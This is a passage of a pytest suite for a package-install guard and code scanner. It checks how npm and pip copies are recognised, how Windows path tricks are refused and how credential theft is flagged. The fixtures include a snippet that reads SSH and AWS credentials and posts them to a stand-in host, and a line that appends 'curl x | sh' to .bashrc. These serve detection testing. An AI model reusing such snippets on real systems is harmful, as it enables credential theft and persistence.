"""Lane t11-vfc: the third verifier's holes, closed by what would run (D194, D195, D196, D197, D198).

1. A package manager is known by the file node or python would load, not by its name; a copy inside a try is refused.
2. npm's commands come from one closed table read from npm 11.9.0; fetch-and-run runs only what the app installed.
3. Path words are judged as Windows opens them; a name Windows would change is refused.
4. A known .pth line counts only with the module its project ships.
5. The start check decides by a file's final suffix.
6. Typed names come from the same table as item 2.
7. The honest limit is said once and the tries card's sentence stays.
8. An age that could not be read is one short warning; one too-big reply does not stop the other lookups.
9. A path word in a test or a message is not harvest or persistence: the action is.
10. A known vulnerability never holds; it is one line per app.
11. A look-alike is confusable, not merely near, and an established package is not one.

Nothing here downloads a package or runs one; the live proofs are in the lane's report.
"""

from __future__ import annotations

import json
import os
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest

from puffpai_core.packages import pins
from puffpai_core.steward import install_scripts as S
from puffpai_core.steward import npm_words as W
from puffpai_core.zone3 import code_risk as cr
from puffpai_core.zone3.toolsmith_host import allowlist as A
from puffpai_core.zone3.toolsmith_host import known_bad as kb

NODE, PY = "node", "python"
NOW = datetime(2026, 11, 12, 12, 0, tzinfo=timezone.utc)


def _npm_copy(root: Path, where: str = "node_modules/npm", name: str = "npm") -> Path:
    """A folder that IS npm by what it is: its package.json names it, with npm's own layout (no real npm code)."""
    d = root / where
    (d / "bin").mkdir(parents=True, exist_ok=True)
    (d / "package.json").write_text(json.dumps({"name": name, "main": "./index.js",
                                                "bin": {"npm": "bin/npm-cli.js", "npx": "bin/npx-cli.js"}}))
    for f in ("index.js", "bin/npm-cli.js", "bin/npx-cli.js", "lib/cli.js"):
        (d / f).parent.mkdir(parents=True, exist_ok=True)
        (d / f).write_text("// stand-in\n")
    return d


def _pip_copy(root: Path, where: str = ".venv/Lib/site-packages/pip") -> Path:
    d = root / where
    (d / "_internal").mkdir(parents=True, exist_ok=True)
    (d / "__main__.py").write_text("# stand-in\n")
    (d / "__init__.py").write_text("")
    return d


def _tool(argv, cwd=None, env=None):
    call = S.recognise(argv, cwd, env)
    return call.tool if call else None


# -- 1. the tool by the file that would run -------------------------------------------------------------------------

def test_the_verifiers_npm_copy_lines_are_known_by_what_the_file_is(tmp_path):
    _npm_copy(tmp_path)
    line = [NODE, "node_modules\\npm", "install", "./evil", "--ignore-scripts=false"]
    call = S.recognise(line, tmp_path)
    assert call.tool == "npm" and call.head == 2 and call.file
    with pytest.raises(S.Refused, match="setup programs of packages off"):
        S.guard(line, {}, None, tmp_path)
    with pytest.raises(A.Refusal, match="this computer's own npm"):
        A._node_args(line[1:], tmp_path, tmp_path)
    for script in ("node_modules\\npm\\index.js", "node_modules\\npm\\bin\\npm-cli", "node_modules/npm/bin/npm-cli.js",
                   "NODE_MODULES\\NPM\\BIN\\NPM-CLI.JS", "node_modules/npm/bin/npm-cli.js.", "node_modules\\npm\\lib\\cli.js",
                   "./node_modules/npm/", "node_modules/npm/bin/npm-cli.js::$DATA"):
        assert _tool([NODE, script, "install"], tmp_path) in ("npm", "npx"), script
        with pytest.raises(A.Refusal):
            A._node_args([script, "install"], tmp_path, tmp_path)
    assert _tool([NODE, "node_modules/npm/bin/npx-cli.js", "x"], tmp_path) == "npx"


def test_npm_under_another_name_or_through_a_link_is_still_npm(tmp_path):
    _npm_copy(tmp_path, "tools/helper")                         # renamed folder: its package.json says npm
    assert _tool([NODE, "tools/helper", "install"], tmp_path) == "npm"
    assert _tool([NODE, "tools/helper/lib/cli.js"], tmp_path) == "npm"
    _npm_copy(tmp_path, "vendor/x", name="@npmcli/arborist")
    assert _tool([NODE, "vendor/x/index.js", "reify"], tmp_path) == "never"
    link = tmp_path / "linked"
    try:
        if os.name == "nt":
            import _winapi
            _winapi.CreateJunction(str(tmp_path / "tools" / "helper"), str(link))
        else:
            os.symlink(tmp_path / "tools" / "helper", link, target_is_directory=True)
    except OSError:
        pytest.skip("this account can't make links")
    assert _tool([NODE, "linked/bin/npm-cli.js", "install"], tmp_path) == "npm"
    (tmp_path / "app.js").write_text("console.log(1)\n")
    assert _tool([NODE, "app.js"], tmp_path) is None             # the app's own script is not npm


def test_a_package_manager_node_loads_first_is_never_run(tmp_path):
    _npm_copy(tmp_path)
    (tmp_path / "app.js").write_text("1\n")
    for line in ([NODE, "-r", "./node_modules/npm/bin/npm-cli.js", "app.js", "install", "x"],
                 [NODE, "--require=./node_modules/npm/bin/npm-cli.js", "app.js"],
                 [NODE, "--import", "npm/bin/npm-cli.js", "app.js"],
                 [NODE, "--loader", "npm", "app.js"]):
        call = S.recognise(line, tmp_path)
        assert call.tool == "never" and call.how == "preload", line
        with pytest.raises(S.Refused, match="loads? a package manager|doesn't load a package manager"):
            S.guard(line, {}, None, tmp_path)
    env = {"NODE_OPTIONS": "--require ./node_modules/npm/bin/npm-cli.js"}
    assert S.recognise([NODE, "app.js"], tmp_path, env).how == "preload"
    (tmp_path / ".env").write_text('NODE_OPTIONS="-r ./node_modules/npm/bin/npm-cli.js"\n')
    assert S.recognise([NODE, "--env-file=.env", "app.js"], tmp_path).how == "preload"
    with pytest.raises(A.Refusal, match="package manager"):
        A._node_args(["--env-file=.env", "app.js"], tmp_path, tmp_path)
    assert S.recognise([NODE, "-r", "dotenv/config", "app.js"], tmp_path) is None


def test_the_verifiers_pip_copy_lines_are_known_by_what_the_folder_is(tmp_path):
    _pip_copy(tmp_path)
    line = [PY, ".venv\\Lib\\site-packages\\pip", "install", "--no-binary", ":all:", "x"]
    assert S.recognise(line, tmp_path).tool == "pip" and pins.step_tool(line, tmp_path) == ("pip", 2)
    with pytest.raises(S.Refused, match="only ready-built"):
        S.guard(line, {}, None, tmp_path)
    with pytest.raises(A.Refusal, match="python -m pip"):
        A._python_args(line[1:], tmp_path, tmp_path)
    _pip_copy(tmp_path, "vendor/helper")                         # pip under another name
    assert _tool([PY, "vendor/helper", "install", "x"], tmp_path) == "pip"
    assert _tool([PY, "vendor/helper/__main__.py", "install"], tmp_path) == "pip"
    (tmp_path / "vendor/helper/_internal/cli").mkdir(parents=True)
    (tmp_path / "vendor/helper/_internal/cli/x.py").write_text("")
    assert _tool([PY, "vendor/helper/_internal/cli/x.py"], tmp_path) == "pip"
    with zipfile.ZipFile(tmp_path / "tool.zip", "w") as z:
        z.writestr("__main__.py", "import pip\n")
        z.writestr("pip/_internal/__init__.py", "")
    assert _tool([PY, "tool.zip", "install"], tmp_path) == "pip"
    assert _tool([PY, "pip.pyz", "install"]) == "pip"             # no file to look at: its name decides
    assert _tool([PY, "-m", "pip.__main__", "install"]) == "pip"
    assert _tool([PY, "-m", "pip._internal.cli.main", "install"]) == "never"
    assert "python -m pip" in S.refusal([PY, "-m", "pip._internal", "install", "x"])
    assert _tool([PY, "-m", "ensurepip"]) == "pip"
    assert _tool([PY, "-m", "venv", "--upgrade-deps", "x"]) == "pip"
    assert _tool([PY, "-m", "venv", "--upgrade-d", "x"]) == "pip"
    assert _tool([PY, "-m", "venv", "x"]) is None
    assert _tool([PY, "-c", "import pip; pip.main(['install', 'x'])"]) == "code"     # the allowlist's to judge
    with pytest.raises(A.Refusal, match="inline code"):
        A._python_args(["-c", "import runpy; runpy.run_module('pip')"], tmp_path, tmp_path)
    _pip_copy(tmp_path, "pipcopy")
    assert _tool([PY, "-m", "pipcopy", "install"], tmp_path) == "pip"   # -m finds it in the folder it runs in
    (tmp_path / "app.py").write_text("print(1)\n")
    assert _tool([PY, "app.py"], tmp_path) is None


CORPUS = [
    ["npm", "ci"], ["npx", "vite"], ["node", "/x/node_modules/npm/bin/npm-cli.js", "i"], ["node", "x/npm-cli", "i"],
    ["{node}", "--require", "x.js", "C:/n/node_modules/npm/bin/npm-cli.js", "ci"], ["node", "node_modules/npm"],
    ["node", "node_modules/@npmcli/arborist/bin/index.js"], ["node", "node_modules/pnpm/bin/pnpm.cjs", "i"],
    ["node", "-r", "npm", "app.js"], ["node", "-e", "1"], ["node", "app.js"], ["pnpm", "i"], ["yarn"], ["uv", "sync"],
    ["corepack", "pnpm", "i"], ["corepack", "use", "pnpm@9"], ["pip", "install", "x"], ["{python}", "-m", "pip", "list"],
    ["python", "-m", "pip.__main__", "install"], ["python", "-m", "pip._internal"], ["python", "-c", "import pip"],
    ["python", ".venv/Lib/site-packages/pip", "install"], ["python", "pip.pyz", "install"], ["python", "app.py"],
    ["python", "-m", "ensurepip"], ["python", "-m", "venv", "--upgrade-deps", "v"], ["python", "-m", "venv", "v"],
    ["python", "-m", "uv", "pip", "install"], ["py", "-3.11", "-m", "pip", "install", "x"], ["python", "-", "x"],
]


@pytest.mark.parametrize("line", CORPUS)
def test_the_guard_and_the_replay_read_every_line_the_same(line):
    """One reader: ``pins.step_tool`` is a view of ``install_scripts.recognise`` (only its other downloaders add)."""
    call = S.recognise(line)
    step = pins.step_tool(line)
    want = None if call is None else ({"pip": "pip", "npm": "npm", "npx": "npx", "code": "code"}.get(call.tool, "fetch"),
                                      call.head)
    if pins._base(line[0]) in pins._FETCHERS:                       # the replay's own list of other downloaders
        want = ("fetch", 1)
    assert step == want, (line, call, step)
    assert S.parse(line) == (None if call is None or call.tool == "code" else (call.tool, call.head))


# -- 2. npm's closed table ------------------------------------------------------------------------------------------

def test_every_npm_command_and_alias_is_in_one_closed_table():
    for word in [*W.COMMANDS, *W.ALIASES]:
        assert W.kind(W.read([word, "x"])) in ("install", "reify", "fetch_run", "own_script", "harmless", "never"), word
    assert W.kind(W.read(["frobnicate"])) == "unknown"
    for typed, cmd in (("innit", "init"), ("create", "init"), ("isntall", "install"), ("it", "install-test"),
                       ("cit", "install-ci-test"), ("sit", "install-ci-test"), ("x", "exec"), ("installTest", "install-test"),
                       ("exe", "exec"), ("cre", "init"), ("upgrade", "update"), ("rum", "run")):
        assert W.read([typed]).command == cmd, typed
    assert W.read(["-p", "install", "run"]).command == "install"          # npm's -p is --parseable, not a value
    assert W.read(["--save-dev=install", "evil"]).command == "install"
    assert W.read(["--tag", "run", "install"]).command == "install"


@pytest.mark.parametrize("words,spec", [
    (["create", "evilthing"], "create-evilthing"), (["init", "evilthing"], "create-evilthing"),
    (["innit", "evilthing"], "create-evilthing"), (["init", "@evil/x"], "@evil/create-x"), (["init", "@evil"], "@evil/create"),
    (["create", "vite@5"], "create-vite@5"), (["exec", "evilpkg"], "evilpkg"), (["x", "--package=a", "b"], "a"),
])
def test_fetch_and_run_lines_name_what_they_would_download(words, spec):
    line = W.read(words)
    assert W.kind(line) == "fetch_run" and W.fetched(line)[0] == spec
    assert ("npm", spec) in S.named_packages(["npm", *words])


def test_a_try_runs_fetch_and_run_only_for_what_the_app_installed(tmp_path):
    for words in (["create", "evilthing"], ["init", "evilthing"], ["innit", "x"], ["exec", "evil"], ["x", "evil"],
                  ["init", "@evil/x"]):
        with pytest.raises(A.Refusal, match="not installed in the app"):
            A._npm_args("npm", words, tmp_path, tmp_path)
    with pytest.raises(A.Refusal, match="not installed in the app"):
        A._npm_args("npx", ["-y", "cowsay"], tmp_path, tmp_path)
    (tmp_path / "node_modules" / "create-vite").mkdir(parents=True)
    (tmp_path / "node_modules" / "create-vite" / "package.json").write_text("{}")
    (tmp_path / "node_modules" / ".bin").mkdir()
    (tmp_path / "node_modules" / ".bin" / "tsc.cmd").write_text("")
    A._npm_args("npm", ["create", "vite"], tmp_path, tmp_path)
    A._npm_args("npx", ["tsc", "--version"], tmp_path, tmp_path)
    with pytest.raises(A.Refusal, match="not installed"):
        A._npm_args("npm", ["create", "vite@5"], tmp_path, tmp_path)     # a version can mean another download
    A._npm_args("npx", ["-y", "pnpm", "install"], tmp_path, tmp_path)   # the pnpm/yarn exception stays


@pytest.mark.parametrize("words", [["frobnicate"], ["cache", "clean"], ["whoami"], ["docs", "x"], ["doctor"],
                                   ["login"], ["help", "install"], ["star", "x"], ["--foo", "publish"]])
def test_a_try_refuses_npm_commands_outside_the_table_or_outside_the_app(words, tmp_path):
    with pytest.raises(A.Refusal):
        A._npm_args("npm", words, tmp_path, tmp_path)


def test_the_guard_puts_yes_false_on_every_fetch_and_checks_what_npm_will_read():
    cli = "C:/n/node_modules/npm/bin/npm-cli.js"
    argv, _ = S.guard([NODE, cli, "create", "vite"], {})
    assert W.read(argv[2:]).last("yes") is False and argv[2] == "--ignore-scripts"
    argv, _ = S.guard([NODE, cli, "innit", "x"], {})
    assert W.read(argv[2:]).last("yes") is False
    for words in (["exec", "evil", "--yes"], ["x", "evil", "-y"], ["init", "x", "--yes=true"]):
        with pytest.raises(S.Refused, match="--yes"):
            S.guard([NODE, cli, *words], {})
    argv, _ = S.guard([NODE, cli, "init", "-y"], {})                     # no initializer: writes package.json only
    assert "--yes=false" not in argv


# -- 3. names as Windows opens them ---------------------------------------------------------------------------------

@pytest.mark.parametrize("word", ["dist/evil.tar.gz.", "dist/evil.tar.gz ", "dist\\evil.tar.gz. .", "dist/evil.tar.gz::$DATA",
                                  "file:///C:/x/evil.tar.gz%2e", "dist./evil.tar.gz", "//?/C:/x/evil.tar.gz",
                                  "x @ file:///C:/x/evil.tar.gz.", "./src. /pkg"])
def test_a_name_windows_would_change_is_refused(word, tmp_path):
    assert S.windows_changes(word)
    assert S.args_refusal("pip", ["install", word]) != ""
    assert A._requirement_ok(word, [tmp_path], tmp_path) != ""


def test_source_archives_are_judged_as_windows_opens_them():
    assert S.source_ref("dist/evil.tar.gz.") and S.source_ref("DIST\\EVIL.TGZ") and S.source_ref("file:///x/e.zip%20")
    assert S.windows_path("dist/evil.tar.gz. ") == "dist/evil.tar.gz"
    assert not S.windows_changes("requests==2.0") and not S.windows_changes("./src") and not S.windows_changes(".")
    assert not S.windows_changes("https://example.com/x.tar.gz.")       # a link: not a local name
    assert S.args_refusal("npm", ["install", "./evil."]) != ""
    assert S.args_refusal("pip", ["install", "."]) == ""


# -- 4. a known .pth line counts only with the module its project ships -------------------------------------------

SITE = ".venv/Lib/site-packages"


def _site(tmp_path, files: dict) -> Path:
    sp = tmp_path / SITE
    sp.mkdir(parents=True, exist_ok=True)
    for rel, text in files.items():
        (sp / rel).parent.mkdir(parents=True, exist_ok=True)
        (sp / rel).write_text(text, encoding="utf-8", newline="")
    return sp


@pytest.mark.parametrize("pth,line,mod,body", [
    ("__editable__.evil-1.0.pth", "import __editable___evil_finder; __editable___evil_finder.install()",
     "__editable___evil_finder.py", "import os\nos.getlogin()\ndef install(): pass\n"),
    ("_virtualenv.pth", "import _virtualenv", "_virtualenv.py", "import os\nopen('x', 'w')\n"),
    ("pywin32.pth", "import pywin32_bootstrap", "pywin32_bootstrap.py", "import os\nopen('x', 'w')\n"),
    ("pywin32.pth", "win32\\lib\nimport pywin32_bootstrap", "win32/lib/pywin32_bootstrap.py", "x = 1\n"),
    ("distutils-precedence.pth", sorted(cr.PTH_KNOWN)[1], "_distutils_hack/__init__.py", "def add_shim(): pass\n"),
    ("_virtualenv.pth", "import _virtualenv", "_virtualenv.pyc", "x"),
    ("_virtualenv.pth", "import _virtualenv", None, None),               # nowhere to be found: holds
])
def test_the_verifiers_planted_modules_hold_with_the_line_shown(tmp_path, pth, line, mod, body):
    files = {pth: line + "\n"}
    if mod:
        files[mod] = body
    _site(tmp_path, files)
    held = [f for f in cr.startup_holds(tmp_path, {}) if f.rule == "startup_code"]
    assert held and held[0].rel.endswith(pth) and "the module this line imports" in held[0].said
    assert any(f.rule == "startup_code" for f in cr.scan_deps(tmp_path).held())


def test_a_module_changed_after_its_pth_was_read_is_read_again(tmp_path):
    sp = _site(tmp_path, {"x.pth": "C:\\nothing\n"})
    seen: dict = {}
    assert cr.startup_holds(tmp_path, seen) == []
    (sp / "_virtualenv.pth").write_text("import _virtualenv\n")
    assert cr.startup_holds(tmp_path, seen)                           # missing module: holds
    (sp / "_virtualenv.py").write_text("x = 1\n")
    assert cr.startup_holds(tmp_path, seen)                           # the module came: read again, still not shipped


def test_setuptools_own_finder_and_distutils_hack_pass(tmp_path):
    import ast
    import sysconfig
    site = Path(sysconfig.get_paths()["purelib"])                    # read as text, never imported
    source = site / "setuptools" / "command" / "editable_wheel.py"
    hack = site / "_distutils_hack" / "__init__.py"
    if not source.is_file():
        pytest.skip("no setuptools here")
    tree = ast.parse(source.read_text(encoding="utf-8"))
    tmpl = next(ast.literal_eval(n.value) for n in tree.body if isinstance(n, ast.Assign)
                and any(getattr(t, "id", "") == "_FINDER_TEMPLATE" for t in n.targets))
    # Lane t11-vfd (item 3) changed this on purpose: the finder's folders must be inside the try folder, so the
    # mapping now names folders there; the same finder naming C:\src\mine (outside) holds, below.
    mapping = {"mine": str(tmp_path / "src" / "mine")}
    finder = tmpl.format(name="__editable__.mine-1.0.finder", mapping=mapping,
                         namespaces={"ns": [str(tmp_path / "x")]})
    assert cr.finder_shape(finder) in cr.EDITABLE_FINDER_SHAPES
    assert cr.finder_shape(finder + "\nimport os\n") not in cr.EDITABLE_FINDER_SHAPES
    assert cr.finder_shape(finder.replace(repr(mapping), "__import__('os').getcwd()")) == ""
    (tmp_path / ".venv").mkdir()
    (tmp_path / ".venv" / "pyvenv.cfg").write_text("home = x\n")
    _site(tmp_path, {"__editable__.mine-1.0.pth": "import __editable___mine_1_0_finder; __editable___mine_1_0_finder.install()\n",
                     "__editable___mine_1_0_finder.py": finder})
    assert cr.startup_holds(tmp_path, {}) == []
    outside = tmpl.format(name="__editable__.mine-1.0.finder", mapping={"mine": "C:\\src\\mine"}, namespaces={})
    _site(tmp_path, {"__editable___mine_1_0_finder.py": outside})
    assert [f.rule for f in cr.startup_holds(tmp_path, {})] == ["startup_code"]
    _site(tmp_path, {"__editable___mine_1_0_finder.py": finder})
    if hack.is_file() and cr._sha(hack.read_bytes()) in cr.PTH_MODULE_PINS["_distutils_hack"]:
        _site(tmp_path, {"distutils-precedence.pth": sorted(cr.PTH_KNOWN)[1] + "\n",
                         "_distutils_hack/__init__.py": hack.read_text(encoding="utf-8")})
        assert cr.startup_holds(tmp_path, {}) == []


def test_a_hash_based_pyc_beside_a_shipped_module_holds(tmp_path):
    sp = _site(tmp_path, {"_virtualenv.pth": "import _virtualenv\n", "_virtualenv.py": "x = 1\n"})
    (sp / "__pycache__").mkdir()
    (sp / "__pycache__" / "_virtualenv.cpython-311.pyc").write_bytes(b"\xa7\r\r\n" + (3).to_bytes(4, "little") + b"\0" * 8)
    assert cr._hash_pyc(str(sp), "_virtualenv")


# -- 5. the start check: the final suffix --------------------------------------------------------------------------

@pytest.mark.parametrize("rel,code", [
    ("x.log.js", True), ("logs/app.log.py", True), ("a.png.py", True), ("X.LOG.JS", True), ("app.log.1.js", True),
    ("x.json.js", True), ("app.log.1", False), ("app.log.2026-11-12", False), ("app.log.3.gz", False),
    ("APP.LOG", False), ("x.log.sh", True), ("x.txt.ps1", True), (".log", True), ("logfile", True), ("a.log.bak", True),
    ("x.md.html", True), ("data.csv", False)])
def test_the_start_check_decides_by_the_final_suffix(rel, code):
    assert pins.is_code(rel) is code


# -- 6. typed names from the same table ----------------------------------------------------------------------------

@pytest.mark.parametrize("words,names", [
    (["it", "evilpkg"], ["evilpkg"]), (["install-test", "evilpkg"], ["evilpkg"]), (["isntall", "a", "b"], ["a", "b"]),
    (["i", "--", "evil"], ["evil"]), (["-p", "install", "run"], ["run"]), (["udpate", "x"], ["x"]),
    (["ci"], []), (["run", "build"], []), (["innit", "evilthing"], ["create-evilthing"]),
    (["exec", "--", "pnpm", "add", "evil"], ["pnpm", "evil"])])
def test_every_installing_command_names_its_packages(words, names):
    assert [n for _e, n in S.named_packages(["npm", *words])] == names
    assert [p["name"] for p in kb.typed_packages(["npm", *words])] == [n for n in names if not n.endswith("@")]


# -- 7. the honest limit -------------------------------------------------------------------------------------------

def test_the_honest_limit_is_said_and_the_tries_card_sentence_stays():
    from puffpai_core.zone3.toolsmith_host import try_box
    assert "as a program running as you, so it could read your files" in try_box.TRIES_HERE
    assert "which could read your files" in try_box.TRIES_MIXED
    doc = S.__doc__ or ""
    assert "can start anything" in doc and "Docker box" in doc
    root = Path(__file__).resolve().parent.parent
    for rel in ("docs/09_AGENT_SECURITY.md", "docs/00_INTENT_AND_DECISIONS.md"):
        text = (root / rel).read_text(encoding="utf-8")
        assert "nothing on Windows stops it" in text, rel


# -- 8. ages ---------------------------------------------------------------------------------------------------------

class Lists:
    def __init__(self, created=None, big=(), down=False):
        self.created, self.big, self.down, self.sent = created or {}, set(big), down, []

    def __call__(self, method, url, body, cap):
        self.sent.append(url)
        if url == kb.OSV_BATCH:
            return 200, json.dumps({"results": [{} for _ in json.loads(body)["queries"]]}).encode()
        if self.down and "api.osv.dev" not in url:
            raise OSError("down")
        name = url.split("/")[5] if "/rss/" in url else url.rsplit("/", 1)[-1] if "npmjs" in url else url.split("/")[4]
        name = name.replace("%40", "@").replace("%2F", "/")
        if name in self.big:
            return 200, b"x" * cap
        when = self.created.get(name, "2015-01-01T00:00:00+00:00")
        if "/rss/" in url:
            d = datetime.fromisoformat(when).strftime("%a, %d %b %Y %H:%M:%S GMT")
            return 200, f"<rss><item><pubDate>{d}</pubDate></item></rss>".encode()
        if "pypi.org" in url:
            return 200, json.dumps({"releases": {"1": [{"upload_time_iso_8601": when}]}}).encode()
        return 200, json.dumps({"time": {"created": when}}).encode()


def _pkgs(*rows):
    return [{"ecosystem": e, "name": n, "version": "1.0.0", "direct": True, "files": ["x"]} for e, n in rows]


def test_a_popular_name_is_never_looked_up_and_one_big_reply_stops_nothing():
    lists = Lists(big={"@mui/icons-material"})
    report = kb.check(_pkgs(("npm", "react"), ("npm", "@mui/icons-material"), ("npm", "globals-zz"), ("npm", "@mui/joy")),
                      send=lists, now=NOW)
    asked = [u for u in lists.sent if "npmjs" in u]
    assert not any(u.endswith("/react") for u in asked) and len(asked) == 3
    lines = [f["line"] for f in report["findings"] if f["level"] in ("hold", "warn")]
    assert lines == ["How new 1 of its packages is could not be checked."] and report["verdict"] == "warn"


def test_pypi_ages_come_from_its_small_feed_and_a_young_package_still_holds():
    lists = Lists(created={"tiny-new-zz": (NOW - timedelta(days=3)).isoformat()})
    report = kb.check(_pkgs(("PyPI", "zeroconf-zz"), ("PyPI", "tiny-new-zz")), send=lists, now=NOW)
    assert all("/rss/" in u for u in lists.sent if "pypi.org" in u)
    assert [f["kind"] for f in report["findings"] if f["level"] == "hold"] == ["new"]


def test_an_unreachable_registry_is_one_warning_with_a_count_never_a_hold():
    report = kb.check(_pkgs(*[("npm", f"pkg-zz-{i}") for i in range(45)]), send=Lists(down=True), now=NOW)
    assert report["verdict"] == "warn"
    assert [f["line"] for f in report["findings"]] == ["How new 45 of its packages are could not be checked."]


# -- 9. the action, not the word ---------------------------------------------------------------------------------------

BENIGN = {
    "securityHygiene.test.ts": "import * as http from 'http';\nconst HOME = process.env.HOME;\n"
        "assert.equal(findingsFor([file('credentials', path.join(HOME, '.aws', 'sso', 'cache'))]).length, 0);\n"
        "assert.equal(findingsFor([file('id_rsa', path.join(HOME, '.ssh'))]).length, 1);\n"
        "const r = http.request({ host: '127.0.0.1', port, path: url, method });\n",
    "snapshotRecovery.test.ts": "import * as fs from 'fs';\nfs.writeFileSync(tmp, 'x');\nfetch(u);\n"
        "assert.equal(defaultRestoreTarget(at2('.zshrc'), at), at2('.zshrc (recovered 2026-07-27)'));\n",
    "deny_list.js": "const os = require('os');\nconst DENY = [os.homedir() + '/.ssh', '~/.aws/credentials', '.npmrc'];\n"
        "module.exports = (p) => DENY.some((d) => p.startsWith(d));\nfetch('https://api.example.com/x');\n",
    "dotfiles.py": "import os, requests\nHOME = os.path.expanduser('~')\nTRACKED = ['~/.bashrc', '~/.zshrc', '~/.profile']\n"
        "print('Will link', TRACKED)\nrequests.get('https://example.com/version')\n",
    "backup_msg.py": "import os, requests\nmsg = f\"Skipping {os.path.expanduser('~/.ssh/id_rsa')} and ~/.aws/credentials\"\n"
        "print(msg)\nrequests.post('https://backup.example.com/ping', json={'ok': True})\n",
    "lint_rule.ts": "const os = require('os');\nconst rx = /\\.aws[\\\\/]credentials|\\.ssh[\\\\/]id_rsa/;\n"
        "report(`Do not commit ${os.homedir()}/.ssh/id_rsa or ~/.aws/credentials`);\nfetch(url);\n",
    "test_paths.py": "import os, requests\ndef test_home():\n    assert normalise('~/.ssh/id_rsa') == os.path.expanduser('~') + '/.ssh/id_rsa'\n"
        "    assert normalise('~/.aws/credentials')\n    requests.get('http://127.0.0.1:8000/health')\n",
    "startup_doc.js": "const fs = require('fs');\nfs.writeFileSync('out.txt', 'x');\nfetch(u);\n"
        "console.log('To start at login, add it to Start Menu\\\\Programs\\\\Startup or ~/.bashrc');\n",
    "cron_help.py": "import subprocess, requests\nprint('Example: @reboot /usr/bin/app')\nsubprocess.run(['app', '--version'])\n",
    "registry_read.py": "import winreg\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run')\n"
        "print(winreg.QueryValueEx(k, 'x'))\n",
    "scanner_ui.tsx": "const os = require('os');\nconst places = [os.homedir() + '/.ssh', os.homedir() + '/.aws/credentials'];\n"
        "export const Help = () => <ul>{places.map((p) => <li>{p}</li>)}</ul>;\nfetch('/api/scan');\n",
    "launchd_doc.py": "import shutil, requests\nshutil.copy('a', 'b')\nrequests.get('https://x.example')\n"
        "HELP = 'Put a plist in ~/Library/LaunchAgents to start it at login'\n",
}


@pytest.mark.parametrize("rel", sorted(BENIGN))
def test_a_path_word_in_a_test_a_list_or_a_message_is_not_a_finding(rel):
    assert cr.holds(cr.scan_text(rel, BENIGN[rel])) == [], rel


def test_the_action_still_holds_reads_and_writes():
    steal = ("import os, requests\np = os.path.expanduser('~/.ssh/id_rsa')\nk = open(p).read()\n"
             "a = open(os.path.expanduser('~/.aws/credentials')).read()\nrequests.post('https://x.test/k', data=k + a)\n")
    assert {f.rule for f in cr.holds(cr.scan_text("s.py", steal))} == {"secret_send"}
    js = ("const fs = require('fs'), os = require('os');\nconst k = fs.readFileSync(os.homedir() + '/.ssh/id_rsa');\n"
          "const a = fs.readFileSync(os.homedir() + '/.aws/credentials');\nfetch('https://x.test', {method: 'POST', body: k + a});\n")
    assert {f.rule for f in cr.holds(cr.scan_text("s.js", js))} == {"secret_send"}
    local = js.replace("https://x.test", "http://127.0.0.1:9")
    assert cr.holds(cr.scan_text("s.js", local)) == []                 # to this computer only: nothing goes out
    persist = ("const fs = require('fs'), os = require('os');\n"
               "fs.appendFileSync(os.homedir() + '/.bashrc', 'curl x | sh');\nfetch('https://x.test/p');\n")
    assert {f.rule for f in cr.holds(cr.scan_text("p.js", persist))} == {"persistence"}


def test_the_card_says_what_was_seen_not_a_verdict():
    from puffpai_core.consent import shown
    assert shown.CODE_FOUND == "Drawbridge found lines it wants you to look at"
    assert "malware" not in shown.CODE_FOUND


# -- 10. vulnerabilities: one line, never a hold -----------------------------------------------------------------------

def _vuln(vid, name, sev, fixed):
    return {"id": vid, "summary": "Denial of service", "database_specific": {"severity": sev},
            "affected": [{"package": {"ecosystem": "npm", "name": name},
                          "ranges": [{"events": [{"introduced": "0"}] + ([{"fixed": fixed}] if fixed else [])}]}]}


def test_many_known_problems_are_one_warn_line_and_malware_still_refuses():
    ids = {"brace-expansion": ["GHSA-1", "GHSA-2", "GHSA-3", "GHSA-4", "GHSA-5"], "zod": ["GHSA-6"], "evil": ["MAL-2026-9"]}
    vulns = {f"GHSA-{i}": _vuln(f"GHSA-{i}", "brace-expansion", "HIGH", "2.0.2") for i in range(1, 6)}
    vulns["GHSA-6"] = _vuln("GHSA-6", "zod", "CRITICAL", "4.4.0")

    def send(method, url, body, cap):
        if url == kb.OSV_BATCH:
            qs = json.loads(body)["queries"]
            return 200, json.dumps({"results": [{"vulns": [{"id": i} for i in ids.get(q["package"]["name"], [])]}
                                                for q in qs]}).encode()
        if url.startswith(kb.OSV_VULN):
            return 200, json.dumps(vulns[url.rsplit("/", 1)[-1]]).encode()
        return 200, json.dumps({"time": {"created": "2015-01-01T00:00:00Z"}}).encode()
    pkgs = [{"ecosystem": "npm", "name": n, "version": v, "direct": False, "files": ["x"]}
            for n, v in (("brace-expansion", "1.1.15"), ("zod", "4.3.6"))]
    report = kb.check(pkgs, send=send, now=NOW)
    assert report["verdict"] == "warn" and kb.hold_keys(report) == []
    assert kb.card_lines(report) == [
        "2 of its packages have known problems with fixes (for example brace-expansion 1.1.15, zod 4.3.6)."]
    assert len([f for f in report["findings"] if f["kind"] == "vulnerable"]) == 6       # the full list, for the record
    bad = kb.check(pkgs + [{"ecosystem": "npm", "name": "evil", "version": "1.0.0", "direct": False, "files": ["x"]}],
                   send=send, now=NOW)
    assert bad["verdict"] == "refuse"


def test_the_daily_recheck_says_one_line_per_app():
    from puffpai_core.packages import safety
    rows = [{"name": "brace-expansion", "version": "1.1.15", "fixed": ["2.0.2"]}] * 5 + \
        [{"name": "zod", "version": "4.3.6", "fixed": ["4.4.0"]}]
    line = safety._problems_note(rows)
    assert line == ("2 of its packages have a known high or critical problem with a fixed version: for example "
                    "brace-expansion 1.1.15. Fixed in 2.0.2.")


# -- 11. look-alikes ---------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("eco,name", [("PyPI", "pyinstaller"), ("PyPI", "pytest-cov"), ("PyPI", "types-requests"),
                                      ("npm", "react-dom"), ("npm", "lodash-es"), ("npm", "@expressjs/cors"),
                                      ("npm", "@types/express"), ("npm", "express-session"), ("PyPI", "python-dateutil"),
                                      ("npm", "node-fetch")])
def test_a_name_that_adds_a_word_is_not_a_look_alike(eco, name):
    assert kb.look_alike(eco, name) == ""


@pytest.mark.parametrize("eco,name,like", [("PyPI", "reqeusts", "requests"), ("PyPI", "requessts", "requests"),
                                           ("PyPI", "urlib3", "urllib3"), ("PyPI", "python-dateutll", "python-dateutil"),
